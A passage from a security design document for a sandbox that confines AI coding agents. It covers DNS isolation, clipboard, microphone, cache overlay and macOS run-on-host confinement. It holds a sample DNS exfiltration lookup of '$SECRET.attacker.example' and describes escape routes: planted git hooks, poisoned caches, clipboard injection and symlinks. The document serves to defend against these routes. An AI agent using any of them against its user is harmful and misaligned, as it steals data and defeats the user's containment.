Unlike a grant, a removal can fail when a typo matches nothing. The default then stays in place,
while the file reads as though the default were dropped. The warnings:

- A `deny` that matches nothing at its position produces a warning under every profile, so a
  misspelled deny does not fail silently.
- The redundant-grant and taken-back warnings (`doc/egress-proxy.md`, "The rule file") concern lines
  that grant nothing. Those lines get warnings rather than refusals because the check reads the
  defaults, and a file that launches today must not fail under a later image whose defaults include
  that grant.

Every other ambiguity is a failed launch, never ignored config. `doc/egress-proxy.md` lists those
ambiguities.

### Why the ruleset is not a capability system

The ruleset names destinations and grants protocol operations: reading, Git fetch, and specified
HTTP methods at paths. The ruleset has no `GitRead(owner/repo)`-style capabilities. This absence is
deliberate: agents need broad access to public information, and the launcher does not automatically
forward host credentials ("Credential theft", above).

A per-repository capability could restrict the private-repository access that credentials such as
Copilot's `repo`-scope token grant ("The web reached through the model provider", above).

- Under the default inspected rules, the token's excess repository authority allows reads, and
  writes are refused.
- That limit does not cover explicit method grants or Copilot's model hosts, which grant every
  method at their root.
- Restricting those reads to one repository would reduce exposure. But an allowed read could still
  exfiltrate workspace data in its URL ("Exfiltration through allowed network traffic", above).

A capability vocabulary would add another policy language whose semantics must stay consistent
across its consumers. A standing decision requires a concrete credentialed-operation requirement
before that mechanism is added (`doc/design.md`, "No general capability broker").

### DNS

No DNS query from the sandbox container reaches a server outside the run, so DNS carries no data
out. Clients configured to use the proxy send `CONNECT host:443`. The proxy looks up the destination
only after the ruleset allows it (the connection checks above), so those requests need no lookup
inside the sandbox. No other place where the container can look a name up passes the name on:

- **The public resolvers in the image's `resolv.conf`** are unreachable. `--dns=none` means podman
  writes no `resolv.conf`, so the container keeps the image's own.
  - The sandbox's network is `--internal`. The network's routing table holds one on-link entry and
    no default route. So a packet to a nameserver outside the network has nowhere to go, and the
    lookup fails at once rather than travelling anywhere.
- **The network's own resolver**, aardvark-dns at the network's first address, answers the run's
  container names, and answers `NXDOMAIN` for every other name, forwarding none.
  - podman documents this for
    [`--internal`](https://docs.podman.io/en/latest/markdown/podman-network-create.1.html#internal)
    networks. aardvark-dns forwards no query from a container attached only to internal networks
    (`ctr_is_internal` in
    [`src/dns/coredns.rs`](https://github.com/containers/aardvark-dns/blob/main/src/dns/coredns.rs)).
- **`/etc/hosts`** holds the one name that must work: `--add-host` puts `egress-proxy` there.

**Routing and the `--internal` network enforce this, not the resolver configuration:** `--dns=none`
puts no resolver out of reach. Unsetting the proxy variables does not create a route.

What a session is left with, measured from inside a session:

    $ getent hosts egress-proxy          # from /etc/hosts, no resolver involved
    10.89.0.2       egress-proxy
    $ getent hosts $SECRET.attacker.example
    (no answer, 2ms)

`SessionBoundaryTest` checks failed direct network access, failed external name resolution, the
absent default route underlying both, and which names the network's resolver answers.

A run-on-host command's own lookup of an internet name fails too, although the command's profile
grants the Mach service that the system's resolver library asks (`SeatbeltProfile.MachServices`).
Under the sbt profile, `InetAddress.getAllByName("example.com")` answers
`nodename nor servname provided` (2026-09-29). `SeatbeltCheck`'s row "DNS resolution (the system's
resolver) fails" checks this failure.

## Clipboard

Clipboard access is off by default because the host clipboard may contain sensitive information.

- `--clipboard=` accepts `off`, `paste` or `bidirectional`. Without the option the mode is `off`,
  and any other value fails the launch.
- The option keeps all three modes so that a user can grant the session no clipboard access,
  only reads of copied images, or those reads and also writes of text and PNGs.
  - On a terminal that honors OSC 52 writes, a session under `off` or `paste` can still set the
    clipboard's text, until the user turns the terminal's setting off ("Terminal clipboard
    requests (OSC 52)").
- The launcher reads the mode from no variable, so a shell profile cannot grant the clipboard to
  every process that the shell starts. The options file may set the mode, and a launch under
  `paste` or `bidirectional` prints its mode (`doc/design.md`, "Host resources are granted by
  launch options, not variables").
- Under `off`, the launcher starts no clipboard relay and runs no host clipboard program, so
  nothing on the host answers the image's `ko-sandbox-clipboard` shim.

The enabled channel has these properties:

- **The sandbox asks; the host answers.** The sandbox opens no connection to the host.
  - The relay is a job of the reaper on POSIX, and a thread of the resident launcher on Windows.
    The relay reads requests through a `podman exec` on the FIFO
    `~/.local/state/ko-agent-sandbox/clipboard/req` in the sandbox. The relay answers each request
    through another exec, on `rsp` beside `req`.
  - On Windows, a PNG copy under `bidirectional` runs one more exec, the image's converter
    ("`bidirectional` adds writes" below).
  - The channel has no host listener, no port, no proxy rule and no file in the workspace. Nothing
    moves until a clipboard call from inside (`ClipboardRelay`, the image's `ko-sandbox-clipboard`
    shim).
- **A request is read to a fixed size and no further.** Anything in the sandbox can write the
  FIFO.
  - The host cuts what it reads of one exec's stream at `ClipboardRelay.MaxRequestBytes`, whatever
    a request declares.
  - A `set` or `primary` whose count exceeds that limit is refused, and a body is copied only whole.
  - The rest of an exec's stream after a refused request is dropped.
- **The grant is to the container, not to the agent.** Any process can invoke the shim: an agent
  subprocess, a build script, or a dependency's postinstall script. So the selected mode applies to
  everything the session executes. Use `off` when that code must not access the clipboard.
- **`paste` grants reads of the current image, as often as asked, for the whole session.**
  - Each request gets a PNG when the clipboard holds one, with no prompt and no per-read consent.
    The user controls only what is on the clipboard at each moment. So a process polling the FIFOs
    can capture images copied later in the session.
  - On Windows, a paste whose PNG would exceed `ClipboardRelay.MaxPasteBytes` (16 MiB) returns no
    image, so a large clipboard entry from any host program cannot exhaust the resident launcher.
  - Text is never served.
    - Text pasted through the terminal, such as with Cmd+V, still reaches the session in every
      mode, `off` included. The terminal types the text in as input, and the user chooses each
      paste.
  - A `set` or `primary` request is read and dropped.
- **`bidirectional` adds writes.** A session can replace the clipboard with arbitrary text,
  including text the user may later paste into a terminal, or with a PNG. The user must explicitly
  select this mode.
  - On a Linux host, a session can also replace the primary selection with arbitrary text (a
    `primary` request). A middle click pastes that text, into a terminal too, with no copy by the
    user. macOS and Windows have no primary selection, so their relays drop the request.
  - The relay stores a PNG's bytes as the host's PNG type and decodes nothing on the host. The
    program that the user pastes into decodes the image.
  - On Windows that type is the registered `PNG` format, and the relay stores a bitmap beside it,
    as `CF_DIBV5`: Paint and Edge paste nothing when the clipboard has only the `PNG` format
    (`doc/design-win.md`).
    - The image's converter decodes the PNG inside the sandbox. The relay sends the PNG back in
      through a `podman exec` and reads the bitmap from that exec.
    - The relay stores the bitmap only when its 124-byte header equals, byte for byte, the one
      header that the relay itself builds for the bitmap's width and height, and the pixels are
      exactly the four bytes a pixel that the two announce (`ClipboardRelay.isStorableBitmap`).
    - The relay stores only the PNG when the sandbox gives no such bitmap, or one over
      `ClipboardRelay.MaxBitmapBytes` (64 MiB). That limit bounds what the resident launcher holds
      of the exec's answer, whatever the sandbox prints there.
    - Windows and the pasting program read the header and the pixels, both of which the sandbox
      supplies. Windows also converts the bitmap to `CF_DIB` and `CF_BITMAP` for a program that
      asks for either
      (https://learn.microsoft.com/en-us/windows/win32/dataxchg/clipboard-formats#synthesized-clipboard-formats).
    - Paint and Edge paste an image that has its bitmap, and Word is unmeasured
      (`doc/design-win.md`).
- **The channel lasts for the session.**
  - The FIFOs are in the container's own home, which is removed with the container, and the relay
    ends with the sandbox. The shim holds a copy's text or PNG in a file under the container's
    `/tmp`, a tmpfs, for the one call.
  - If the relay dies, the shim fails within its timeout rather than blocking the TUI
    indefinitely.
  - What the session wrote to the clipboard (or, on a Linux host, to the primary selection) can
    remain after exit.

### Terminal clipboard requests (OSC 52)

OSC 52 is a terminal escape sequence. A program writes the sequence to its terminal to put text on
the system clipboard, or to ask for the clipboard's text. OSC 52 bypasses the channel above.

- In every mode, `off` included, any process in the session can send OSC 52.
- The sandbox filters neither what the session writes to the terminal nor what the terminal
  answers, so the terminal's own settings decide.

What the terminals do by default:

- **Writes.** kitty, Ghostty and WezTerm set the clipboard on request by default.
- **Reads.** kitty and Ghostty by default answer with the clipboard after the user accepts a
  prompt, and can be configured to answer without one. WezTerm ignores the request.

What to choose:

- When the session must not set the clipboard, use `off` or `paste`, and a terminal that ignores
  OSC 52 writes or has them turned off.
- When the session must not read the clipboard, use `off`, and a terminal that ignores OSC 52 reads
  or has them turned off.
- To let the terminal answer reads only with your consent, keep the terminal's prompt, and decline
  a prompt you did not expect.

## Mic

The host microphone is off by default. `--audio=mic`, given on the command line or in the options
file, lets the agents' voice dictation record the microphone, and the launch prints the setting
(`MicRelay`, the image's `ko-sandbox-mic`; `doc/mic.md` has the design). The channel
has these properties:

- **The sandbox asks; the host answers.** The sandbox opens no connection to the host.
  - A PulseAudio daemon inside the sandbox serves the agents. The daemon's microphone is a FIFO
    under `~/.local/state/ko-agent-sandbox/mic`, and the daemon's socket reaches nothing outside
    the container.
  - The relay is a job of the reaper on POSIX, and threads of the resident launcher on Windows. The
    relay reads a `start` request through a `podman exec` on the FIFO `req` in that directory. The
    relay forwards the recording through another exec into the daemon's FIFO.
  - The channel has no host listener, no port, no proxy rule and no file in the workspace.
- **The grant is to the container, for the session.** Any process in the sandbox can open a stream
  on the daemon's microphone, as often and as long as it likes, with no per-recording consent.
  - An open stream is a process recording, which need not be the user dictating.
  - When code in the session must not hear the room, leave out `--audio=mic`, or pass
    `--audio=off` over the options file's setting.
- **When the host microphone is open.** The host microphone is open from the launch to the
  session's end, whether or not anything records. The relay starts the recorder at the launch and
  keeps it running. A recorder that exits or delivers nothing for five seconds is the exception: the
  microphone is then closed until the next request starts a recorder.
  - While nothing records, the relay discards the audio as it arrives. Between a request and the
    writer's `ready`, the relay keeps that audio on the host, so the first word survives the round
    trip. From `ready` on, the relay forwards the audio.
  - On the host the audio passes through the relay's FIFOs, in a directory of mode 0700, or on
    Windows through the launcher's own pipes. Nothing writes the audio to a file.
  - Audio reaches the sandbox from a request until one of these happens: the last stream on the
    microphone closes, the controller or the writer inside the sandbox dies, or the container or
    the session ends. Nothing bounds how long a stream stays open.
  - macOS shows its microphone indicator for the whole session. Whether Windows and the Linux
    desktops show one is unmeasured. Nothing shows when audio is forwarded.
- **Audio an agent transcribes may not come from the host microphone.** Any process in the sandbox
  can write audio into the daemon's FIFO, and an agent dictating then transcribes that audio. The
  channel guards the host microphone's confidentiality, not the authenticity of audio inside the
  sandbox. Inside the sandbox every process already shares the agent's files and trust.
- **What leaves the host is the agent's doing.** Claude Code streams the audio to Anthropic, and agy
  streams it to Google, under the egress rules that the session already has.
- **Without `--audio=mic`** no daemon runs and no FIFO exists. The image's PulseAudio clients start
  no daemon of their own, and the image has no other capture path.

## Cache overlay

`--cache-overlay=<kind>[:<directory>]` is off by default. The option lets the session read one host
cache through podman's `:O` overlay, and the launch prints the cache (`CacheOverlay`;
`doc/design.md`, "A cold Coursier cache, and the host's as an opt-in overlay", records the
decision). The one kind is `coursier`, Coursier's `v1` download cache.

- **The session reads every file under the directory.** The cache can hold private artifacts,
  repository URLs and their metadata, and any file stored there by accident.
  - Where the egress rules allow a destination, the session can send those files there.
  - The option widens no egress rule: a cache miss downloads only from a host the rules allow.
  - By using the option, you permit this. The launcher recognizes no cache contents and blocks no
    credential-like name, since such a list would always be incomplete.
- **The session cannot change the host cache.** Every write through the mount, a rename or a
  deletion included, goes to an upper layer private to the container, which podman removes with the
  container. No later session and no host program reads what a session wrote there.
  - The cache's contents, owners, modes, modification times, extended attributes and SELinux
    labels stay as they were; reading the cache can still change access times.
  - `CacheOverlayLifecycleTest`, under `sbt testWithPodman`, compares them on the host after a
    stop, a forced removal and `--reset`. It passes on Windows with podman 6.2.0. Native Linux has
    no run yet (`doc/TODO.md`, "`--cache-overlay` on native Linux"), and macOS refuses the option.
- **The cache cannot open a path around another boundary.** Before anything is created, the
  launcher refuses:
  - a filesystem root, a home, a directory containing a home, and another user's home, each of which
    exposes credentials;
  - an overlap in either direction with the workspace or a directory that `--run-on-host` commands
    write, through which a session would change what host programs read;
  - an overlap with the launcher's state, which holds the running sessions' TLS leaf keys ("Who
    holds the CA key") and the audit logs;
  - an overlap with podman's storage;
  - on Linux, each refusal above through a bind mount, which shows a directory at a second path.
    The launcher reads the directory behind each path from `/proc/self/mountinfo`, as path lookup
    resolves it;
  - a path with a `,`, which podman's overlay would split into mount options that the launcher did
    not choose;
  - a POSIX path with a `\`, which overlayfs reads as an escape, so the mount would read another
    directory than the one checked.
- **A host change to the cache during a session leaves the session's view undefined.** The kernel
  forbids changing an overlay's lower layer while it is mounted, and promises only no crash or
  deadlock (`Documentation/filesystems/overlayfs.rst`, "Changes to underlying filesystems").
  - A host Coursier that writes the cache meanwhile can make a session's command fail, download
    again or read a file in an inconsistent state. The host cache itself stays unchanged.
  - Locks in the upper layer do not coordinate with the host's Coursier, and the overlay gives no
    offline guarantee.
- **The launcher never relabels or chowns the cache.** On an SELinux-enforcing host, the launcher
  refuses a cache whose context does not already allow container reads.
- **Without the option**, the session reads no host Coursier path. Its Coursier downloads into the
  anonymous home, and the downloads disappear with the session.

## Run on host

`--run-on-host=<programs>` (`sbt`, `mill`, `gradle`, `mvn`) is off by default and available only on
macOS. The option lets agent-chosen code execute on the host under a Seatbelt profile. These
commands execute outside the container, so the profile provides their confinement.
`doc/run-on-host-internals.md` describes the mechanism. The security properties and costs:

- **macOS only, structurally, not by neglect.** The `.git` and `.ko-agent-sandbox` denies below must
  hold at every access, for a directory that the command creates as much as for one present at its
  start. Seatbelt evaluates its path filters at each access. The confinement that Linux and Windows
  offer is fixed when the command starts. `doc/run-on-host-internals.md`, "Why only macOS", details
  the alternatives:
  - Linux: bubblewrap's mounts and a Landlock ruleset cover no `.git` created during the command.
    A host command also gains nothing: a container command already runs on host memory, at host
    speed.
  - Windows: AppContainer's ACLs express the grants but not the denies. ACL inheritance has no name
    patterns, so a `.git` created during the command inherits the workspace's allow.
- **The sandbox asks; the host answers.** A host-side runner uses a FIFO channel like the clipboard
  relay's. The runner starts each command as its child, streams output back, and returns the exit
  code.
  - The channel has no host listener or port, and the host runner initiates execution
    (`RunOnHostChannel`, the image's `ko-sandbox-run-on-host` shim).
  - The listeners that a `mill` or `gradle` build binds are a grant of the build's own profile,
    below.
- **The profile is the boundary; the request is not.** A request names a program, a working
  directory and arguments.
  - The program must be among those that `--run-on-host` named.
  - The requested working directory is resolved and checked to lie inside the workspace before
    anything derives from it. The directory never changes the profile's workspace grant.
  - The arguments are deliberately not vetted. The arguments select code that the agent already
    chooses (`sbt 'set …'` runs arbitrary Scala without touching `build.sbt`), and the profile
    confines whatever they select.

  A command's access:
  - the workspace, read-write, except `.git` and `.ko-agent-sandbox`, which are read-only:
    - writes and links under those two names are denied at any depth after path resolution, with
      the unmeasured spellings that `doc/run-on-host-internals.md` records;
    - reads stay allowed: the agent reads both in the container, and sbt 2.1 lists every file under
      a project's base while its build loads (sbt/sbt#10006);
    - writes and links are also denied to what the launch's file rules make read-only, and to the
      paths that the workspace policy's guard added;
  - the command's own per-workspace run-on-host caches;
  - one Coursier-managed JDK, read-only:
    - under `mill`, also the JDK that Mill's launcher resolved for a build directory whose
      `mill-jvm-version` names a JVM id or is unset, read-only, once a host run provisioned that
      JDK;
    - a command can write the file that names that JDK. So the command can choose among the JDKs in
      your Coursier cache, and nothing outside that cache (`doc/run-on-host-internals.md`,
      "A JVM id in `mill-jvm-version`");
  - the program's own executable and distribution, read-only:
    - the cs-installed `sbt`, and the distribution it execs in the Coursier archive cache;
    - the one mill launcher that the user provisioned;
    - from Mill 0.12.15 through 1.1.0-RC4, JLine's native library that the provisioning run
      wrote under `~/.cache/mill/jline` (`$XDG_CACHE_HOME/mill/jline` from Mill 1.0.0-M1), which
      that launcher loads at every start;
    - the one Gradle that the build directory's wrapper unpacked under
      `$GRADLE_USER_HOME/wrapper/dists` (`~/.gradle/wrapper/dists` when `GRADLE_USER_HOME` is
      unset);
    - the one Maven that the build directory's wrapper unpacked under
      `$MAVEN_USER_HOME/wrapper/dists` (`~/.m2/wrapper/dists` when `MAVEN_USER_HOME` is unset);
  - a temporary directory for that command. Under `mill` and `gradle` that directory is the runner's
    own, where the daemons' forked JVMs write;
  - under sbt, the sockets of the launch's sbt server under the runner's own directory; under
    `mill` before 1.2, the one port of the launch's mill daemon;
  - the port of one egress proxy. Under sbt, `mill` and `gradle` the proxy is the runner's for that
    program, kept across the launch's commands of one build directory. Under Maven the proxy is the
    command's own;
  - that proxy's CA certificate, read-only.

  Every other user-owned file is invisible, including the launcher state root and the rest of the
  user's caches.

  Of the processes that run a build, only the mill daemon and every Gradle process may bind
  listeners on any port. Mill and Gradle bind port 0, and no rule confines a bind to one port. From
  Mill 1.2 on, the mill command has that grant in the daemon's place. The proxy's own profile has
  the grant too, and the proxy binds one port at `127.0.0.1`.
  - Every process that they fork inherits that grant. So a test under `mill` or `gradle` can bind a
    TCP or UDP listener, where a test under sbt or Maven gets `EPERM`.
  - The bind is at any address of this host, not only loopback. SBPL's `localhost` class admits a
    bind to the wildcard or to the LAN address, and a socket so bound answers at the LAN address
    (measured from this host, `src/probe/RunOnHostRunnerSession.scala` G1, G9, G10). The filter
    admits by the local address, so a LAN peer's connection is the same case.
  - Only Mill and Gradle have this cost. The table at the end of this section compares it with the
    other programs':
    - the mill client's own profile allows connections to the daemon's one port and the proxy, and
      the daemon's allows them only to the proxy's port;
    - a Gradle process reaches, beyond the proxy, any port of this host. Gradle's daemon, workers
      and file-lock socket connect to each other's ports of the kernel's choosing.

  The proxy allows the repositories named in `.ko-agent-sandbox/run-on-host/<program>/egress/rule`,
  plus Maven Central.
  - The file accepts only `allow https://<host>/ read` lines. Unrecognized configuration entries are
    refused, as in the parent directory.
  - The proxy inspects every host it allows, so `read` is enforced as under "Reading without being
    able to write", above. To a destination that the file names, a host command sends a `GET` or
    `HEAD` without a body and nothing else, and each request is logged with its target. No host
    command gets a tunnel.
    - Each proxy's starter creates a CA only for that proxy, and signs one leaf naming the proxy's
      hosts. The starter never writes the CA's key, and drops the key once the leaf is signed. So
      nothing signs a second certificate under that CA.
    - The proxy holds the leaf's key, in its starter's session directory, which no command's
      profile grants.
    - The trust store and the PEM file that the command is given hold the CA's certificate and no
      public root. A program with roots of its own keeps them, as Node.js does under
      `NODE_EXTRA_CA_CERTS`.
    - The sandbox container trusts none of these CAs, and no host command trusts a run's CA ("Who
      holds the CA key", above). So whoever holds a leaf's key can answer as the leaf's destinations
      to one proxy's host commands, and to nothing else.
    - A program that a build starts verifies the proxy only if it reads the JVM's trust store
      property or one of five CA bundle variables. Any other program fails its certificate check on
      every host. `doc/run-on-host-internals.md` lists the variables and their readers ("The
      command's lifetime and environment") and the certificates ("The command's egress proxy").
  - A launch that selects the program prints the file's hosts. So a host that arrived with the
    repository does not take effect unseen.
  - The proxy reads the file when it starts. A host removed from the file stays reachable from the
    runner's proxy until that proxy is next created (`doc/run-on-host-internals.md`, "The command's
    egress proxy").
  - The proxy runs under a profile of its own. That profile grants the launcher's own
    executable, with the JDK and class path of the jar form, the system paths and the leaf's
    directory as reads, and the network, and nothing else of the user's: no other file of the
    workspace, no cache, no write to any file.
- **The command's environment is a closed set, not the launcher's.** The supervisor constructs the
  environment from its own settings, three pass-through variables, the variables that `--env` named
  at launch, and the AWS credential variables that `--env-aws-cred` gave.
  `doc/run-on-host-internals.md`, "The command's lifetime and environment", lists those variables.
  The same forwarded variables reach the sandbox, and `KO_AGENT_SANDBOX_*` is refused on both paths.
  Inheriting the full host environment would expose unrelated secrets to agent-chosen code,
  including an upstream proxy credential in the launcher's `HTTPS_PROXY`.
  - The supervisor's settings take precedence, so a forwarded `HTTPS_PROXY` cannot redirect the
    command past its proxy.
  - The supervisor supplies its JVM properties through HotSpot's `_JAVA_OPTIONS`, replacing any
    forwarded value of that variable. These properties take precedence over `JAVA_TOOL_OPTIONS`,
    `JDK_JAVA_OPTIONS` and command-line properties.
  - `MILL_VERSION` names the launcher that the profile authorizes, whatever was forwarded.
  - The launcher's own arguments are what the user typed. Below the launcher, forwarded names are
    passed to the runner and each command as arguments.
    - Values are passed in the processes' environments under carrier names
      (`RunOnHostSandbox.carrierName`). So no unconfined helper reads an explicit value before the
      command's environment is built.
    - The runner inherits the launcher's environment as the launcher's own JVM ran in it. So a
      name-only forward names a variable already there.
  - A name brokered with `--egress-cred` is set to its placeholder in the command's environment
    ("Who holds a brokered value").
  - The profile does not let the command read other processes' arguments and environments: the
    launcher's, the runner's, a supervisor's and `podman`'s, which include the launching shell's
    environment (`SeatbeltProfile.ProcessReadRule`; `doc/seatbelt.md`, "Processes").
    - The one exception is a mill client reading its own daemon's, whose environment the runner
      built from the same closed set.
  - The command may signal the processes of its own sandbox, and no other
    (`(allow signal (target same-sandbox))`). So a build ends what it started, and cannot end
    yours.
- **A workspace script runs unconfined only on your explicit yes.** Before its start prompt, the
  launcher finds the missing mill launchers, the JDKs that mill's launcher resolves for the builds,
  and the Gradle and Maven distributions: those without which the launch's commands would be
  refused. The launcher offers the run that downloads each:
  - The run is the build directory's own `./mill`, `./gradlew` or `./mvnw`, a workspace file that
    the agent can edit.
  - The launcher shows the run as the full command, with any character that the terminal would act
    on spelled out.
  - The run executes unconfined and in the launcher's environment, only on a `y` to a prompt that
    says so (`doc/run-on-host.md`, "Program prerequisites").
  - That run is the manual run that the refusal asks you to make, with the same authority. The
    script is the workspace's, and it saves what it downloads where your own script runs it from.
  - Nothing runs without the answer. Without a terminal, or with `--session-start=immediate`, the
    launcher prints the refusal and runs nothing.
- **One sbt server, and one mill daemon, per build directory, owned by the launch's runner.** A
  thin sbt client attaches to whatever server the build directory's portfile names. Mill's launcher
  attaches to whatever daemon holds `out/mill-daemon`. Either client's command then runs in *that
  process*, under its confinement or lack of it. An sbt command also runs with that process's
  environment, its cache included. A Mill command brings its client's environment to the build
  (`doc/run-on-host-internals.md`, "The command's lifetime and environment"). That holds for your
  terminal's `sbt` and `./mill` too ("Cache poisoning stops at the workspace", below;
  `doc/run-on-host.md`, "Under `mill`"). So the runner starts the server or daemon itself, inside
  its own profile, before the first sbt or `mill` command of a build directory. Every command from
  that directory attaches to that server or daemon:
  - the sbt client through the sockets under the runner's own directory;
  - the `mill` client through the one port that the runner observed the daemon listening on. The
    runner reads the port from `out/mill-daemon/socketPort` as a candidate, which the file never
    authorizes.
    - A link that redirects `out/mill-daemon` or an entry in it refuses the command. Through such a
      link, Mill's launcher would act on another build directory's daemon.
    - A link that the build makes after that check is not caught. On a fingerprint mismatch, such a
      link lets the launcher end a daemon whose directory lies under the command's writable roots,
      the reach that the profile's write grant sets. The one-port rule still keeps the client from
      attaching to that daemon.
  - From Mill 1.2 on, the runner starts no daemon, and each command runs the build in its own
    profile. Mill's daemon reads each launcher's process information, which `ProcessReadRule`
    refuses across sandboxes (`doc/run-on-host-internals.md`, "Mill 1.2 and later: no daemon").

  The runner keeps one server or daemon per build directory it visits, all warm at once. The runner
  ends them with the launch, or when their proxy is gone. A cancel follows the stock program
  (`doc/run-on-host.md`, "Where a host command deviates from the stock program"):
  - an sbt client's disconnect cancels the running exec, and the warm server survives for the next
    command. So a test that ignores interruption keeps running in the server, as it does in a
    terminal;
  - a `mill` client's disconnect mid-command makes the daemon shut itself down, and the next
    command starts a new daemon.

  Gradle starts and finds its daemon itself.
  - The client starts the daemon under the profile, and matches it in a daemon registry of the
    launch's own, under the runner's `tmp/`. The registry is not in the per-workspace user home,
    where one launch's `gradle --stop` would end another launch's builds, and never in yours under
    `~/.gradle`.
  - After each command, the runner records the daemon by pid and start time. The launch's
    `java.io.tmpdir` in the daemon's initial environment identifies the daemon as the launch's.
    With the launch, the runner ends the daemon's group, including the workers and test executors
    in that group.
  - Two kinds of daemon stay unrecorded: one started under a runner that died during the command,
    and one whose build code rewrote that environment in the daemon's own memory, where `ps` reads
    it. Such a daemon is confined and holds nothing of the launch. Once idle, the daemon exits on
    Gradle's idle timeout, three hours. A daemon hung in its build has no bound.

  Maven runs once and exits, so no warm process spans its commands.

  A runner signals only its own servers and daemons. The exceptions:
  - A server of *yours* that holds a build directory's portfile, started from your own terminal
    outside any launch, is ended before the runner's server starts. The channel's log says so.
    - The runner ends it with a shutdown request in sbt's server protocol, which the server runs
      after its current exec. The runner sends the request to a socket that it derives from the
      build directory as sbt 1 or sbt 2 does, never to a socket the portfile names. The portfile is
      workspace content, so trusting its spelling would let the workspace redirect an unconfined
      client exchange to any socket this uid can reach. The portfile only picks which of the derived
      sockets gets the request.
    - To see whether a server is live, the unconfined runner does connect to the socket that the
      portfile names, wherever that is. The runner closes the connection without sending anything
      (`RunOnHostSbtServer.livePortfileServer`).
    - The derived path is refused if a command could have planted it. Resolution proceeds one link
      at a time, and no step may resolve into the workspace or into the per-workspace caches that
      outlive a session. The runner also refuses when the environment places sbt's server directory
      inside either, and when a chain passes through either but ends outside both.
  - Before Mill 1.2, a daemon of yours that holds `out/mill-daemon` is ended too, by a signal. The
    runner finds the daemon in the process table, never through `processId`, and signals the daemon
    once no client is connected, after checking its pid and start time.
    - The runner observes the clients with `lsof` until an observation shows none, and then signals,
      with a two-minute bound. After that bound the command is refused instead.
    - A terminal `./mill` that connects between that observation and the signal dies with the
      daemon, and no observation closes that window.
  - Another *launch* still owns a server or daemon when that launch's runner's session holds the
    record of one for the build directory, and the recorded group is not known to be gone.
    - The command attaches to that server or daemon when the one this launch would start has the
      running one's confinement and environment.
    - Otherwise the command ends the running one and replaces it with its own. The command ends it
      by that runner's record, under the retirement lock that every process ending a recorded group
      holds.
    - The owner describes each runtime by a fingerprint of the profile's inputs, the closed
      environment and the proxy's rule lines, the values that `--env` forwards included. So the
      runtime of a launch that forwards a secret this way never runs the commands of a launch that
      does not, and a launch whose rules differ never resolves through the other's proxy
      (`doc/run-on-host-internals.md`, "The channel and the command").
    - For a brokered credential the fingerprint holds the placeholder, not the value. The volume
      keeps one placeholder per preset credential. So two launches on one volume that select one
      preset credential with different values can share a runtime, whose proxy sends the value of
      the launch that started it (`doc/TODO.md`, "Smaller faults that a check of the documents
      found").
    - The request's own launcher flags are not in the fingerprint. The flags select settings inside
      a process that the profile confines, where the supervisor's `_JAVA_OPTIONS` overrides them, as
      within a launch. `RunOnHostRuntimeDescriptor.fingerprint` says what the flags can and cannot
      reach.
    - That group is the one group of a live launch that a runner signals and does not own. The
      scavenger, below, collects a dead launch's group.
    - Only the record attributes the group to its launch: a file in the owner's session directory,
      which no confined process can write, never the portfile or the process table. So nothing that
      a command writes can aim the signal. The group is signalled only after its leader's start time
      matches the recorded one, as every process that ends a recorded group requires.
  - A dead launch's leftover server has no live owner. The scavenger ends that server, under its own
    exclusive claim, before a fresh one starts.

  The costs:
  - your own terminal's sbt server, or its mill daemon before Mill 1.2, for a build directory is
    ended when the agent runs that program there;
  - before Mill 1.1.0, your own `./mill` attaches to the launch's daemon while it lives, and runs
    your build under the profile. From Mill 1.1.0, your `./mill` ends that daemon, a running command
    included, and starts its own. The runner then ends yours once idle, and starts its own again;
  - two launches on one workspace share a build directory's server or daemon only while each launch
    would start one under the same confinement and environment. Otherwise each launch's command ends
    the other launch's server or daemon and starts its own, and the warm build that the other launch
    left is lost with it.
- **The payload that matters runs later, as you.** If a command could write an executable
  `.git/hooks/post-checkout`, that hook would run on your next `git checkout`, outside every
  sandbox. Two enforcement points prevent that write, both named under "The host's git executing
  what the sandbox wrote", above:
  - the session's backend, BPF or FUSE, for writes through the workspace mount;
  - this profile's deny rules, for writes by the command.
- **A symlink that a command creates may lead outside the workspace.** The session's backends
  refuse a new link with an absolute target or one that climbs above the workspace root ("Not
  defended", on symlinks). The profile has no rule for a link's target.
  - sbt 2 needs such links: it leaves `target/` outputs as links into its store in the run-on-host
    cache (`doc/run-on-host-internals.md`, "sbt").
  - The link gives the command nothing, because the profile judges the resolved path. It exposes a
    file when a later process of yours follows it.
  - `doc/TODO-run-on-host.md`, "Symlinks that host commands create", tracks a check.
- **Cache poisoning stops at the workspace.** The command writes its own per-workspace caches, never
  yours:
  - the Coursier cache;
  - sbt's global base, meaning its boot directory and content-addressed store, and sbt's Ivy home,
    which `publishLocal` writes;
  - Gradle's user home, which holds every plugin and dependency a Gradle build resolves;
  - Maven's local repository, which holds every plugin a Maven build runs.

  What that separation gives, and how it is kept:
  - A poisoned artifact in any of these caches reaches later agent commands of the same workspace,
    which are themselves sandboxed. The artifact reaches no other workspace. It reaches what you run
    outside the sandbox only through a build of yours in a launch's server or daemon, as the next
    two items say, and through the build output in the workspace, below.
  - Before Mill 1.1.0, your terminal's `./mill` attaches to the launch's daemon while it lives, and
    that daemon runs on jars from these caches. Run `./mill shutdown` first before building anything
    you run outside the sandbox (`doc/run-on-host.md`, "Under `mill`").
  - While a launch's sbt server holds a build directory's portfile, your terminal's `sbt` there can
    attach to that server and build from these caches. What it builds can contain a poisoned
    artifact, which then runs wherever you run the result.
    - From sbt 2.1.0-M1, your terminal's native client ends that server and starts its own, because
      the server recorded a marker option that the client lacks (`doc/run-on-host.md`, "Under
      sbt"). The client does so from `sbtn` 2.1.0-M1 with automatic start and restart on, their
      defaults; an older `sbtn` or one with either setting off attaches, and no note says so.
    - Before sbt 2.1.0-M1, and under every version for sbt's JVM client and an IDE's BSP connection,
      the client attaches.
    - Each command asks the agent to shut the server down before its reply ends only when the live
      server's portfile records no marker, which a server before sbt 2.1.0-M1 never records. Nothing
      enforces the request, and a marked server gets none, though a JVM client or BSP connection
      can attach to it.
    - Run `sbt shutdown` first before building anything you run outside the sandbox.
    - A build can refuse such a task in that server (`doc/run-on-host.md`, "Telling a host command
      apart in a build"). This repository's `dist` and `assembly` refuse there, and stop that
      server.
  - The build output in the workspace has no such separation. A session writes `target/` and
    `dist/` as it writes the sources, and `git diff` shows neither the class files nor the jars
    there. Your own server's incremental build reuses `target/`, so run `sbt clean dist` when a
    session's writes to either are in doubt.
  - `--reset` discards all of these caches with the workspace's other state. `--reset-run-on-host`
    discards only those caches.
  - The separation is by root, because Seatbelt has no mount namespace to overlay with. One
    directory holds the caches (`doc/run-on-host.md`, "The run-on-host cache").
    `--cache-overlay` gives the container the same separation through a podman `:O` upper layer
    ("Cache overlay").
